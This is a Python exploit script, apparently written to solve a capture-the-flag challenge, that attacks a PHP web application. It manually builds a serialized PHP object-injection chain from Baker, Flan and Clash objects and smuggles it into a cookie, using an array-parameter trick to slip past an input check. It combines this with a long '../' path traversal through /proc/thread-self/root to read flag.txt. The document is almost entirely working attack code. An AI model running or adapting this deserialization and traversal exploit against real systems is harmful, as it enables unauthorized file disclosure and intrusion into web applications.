import requests
import sys
import re
import urllib.parse

# Target URL
TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:1337"

# Path traversal UUID for getClashSummaryByUuid
# 17 ../ (1 absorbed by 'records', 16 remain) + 2x proc/thread-self/root + flag.txt
# Total after joinpath = 104 chars, substr(0,100) truncates .cof perfectly
traversal = "../" * 17 + "proc/thread-self/root/proc/thread-self/root/flag.txt"

# Build serialized PHP payload manually (no f-strings to avoid brace escaping issues)
NUL = "\x00"

def php_protected(name):
    """Create protected property key for PHP serialization"""
    key = NUL + "*" + NUL + name
    return f's:{len(key)}:"{key}"'

# Build each object
baker_props = (
    php_protected("name") + ';s:7:"exploit";' +
    php_protected("flans") + ";a:0:{}"
)
baker = f'O:5:"Baker":2:{{{baker_props}}}'

inner_flan_props = (
    php_protected("name") + ';s:5:"dummy";' +
    php_protected("size") + ";i:5;" +
    php_protected("weight") + ";i:3;" +
    php_protected("sturdiness") + ";i:3"
)
inner_flan = f'O:4:"Flan":4:{{{inner_flan_props}}}'

clash_props = (
    php_protected("flan1") + f";{baker}" +
    php_protected("flan2") + f";{inner_flan}" +
    php_protected("winnerName") + ';s:6:"winner";' +
    php_protected("resultDetails") + ';s:7:"details"'
)
clash = f'O:5:"Clash":4:{{{clash_props}}}'

outer_flan_props = (
    php_protected("name") + f";{clash}" +
    php_protected("size") + ";i:5;" +
    php_protected("weight") + ";i:3;" +
    php_protected("sturdiness") + ";i:3"
)
outer_flan = f'O:4:"Flan":4:{{{outer_flan_props}}}'

payload = f'a:1:{{s:5:"flans";a:1:{{i:0;{outer_flan}}}}}'

# Verify payload structure
print("Payload length:", len(payload))
print("Contains Clash:", "Clash" in payload)
print("Contains Baker:", "Baker" in payload)

# URL-encode the payload for cookie transport (null bytes -> %00)
encoded_payload = urllib.parse.quote(payload, safe='')

# First, get a session with a baker name
s = requests.Session()
s.post(TARGET, data={"baker_name": "hacker"})
session_id = s.cookies.get("PHPSESSID", "test")

# Send the exploit using raw Cookie header
# Cookie: flans[]=<payload> (array bypass for is_bad check)
# GET params: side=ClashSummaryByUuid, args=<traversal>
params = {"side": "ClashSummaryByUuid", "args": traversal}
cookie_header = f"PHPSESSID={session_id}; flans[]={encoded_payload}"
headers = {"Cookie": cookie_header}

url = TARGET + "?" + urllib.parse.urlencode(params)
r = requests.get(url, headers=headers, allow_redirects=False)

print("Status:", r.status_code)
print()

# Look for flag in HTML comments and response body
flag_match = re.search(r'MCTF\{[^}]+\}', r.text)
if flag_match:
    print("FLAG:", flag_match.group())
else:
    # Print HTML comments for debugging
    comments = re.findall(r'<!--.*?-->', r.text)
    print("HTML comments:")
    for c in comments:
        print(" ", c)
    print()
    # Check for errors
    if "Fatal error" in r.text or "Warning" in r.text:
        print("Errors found in response:")
        for line in r.text.split("\n"):
            if "error" in line.lower() or "warning" in line.lower():
                print(" ", line.strip()[:200])
    print()
    print("Full response (last 2000 chars):")
    print(r.text[-2000:])
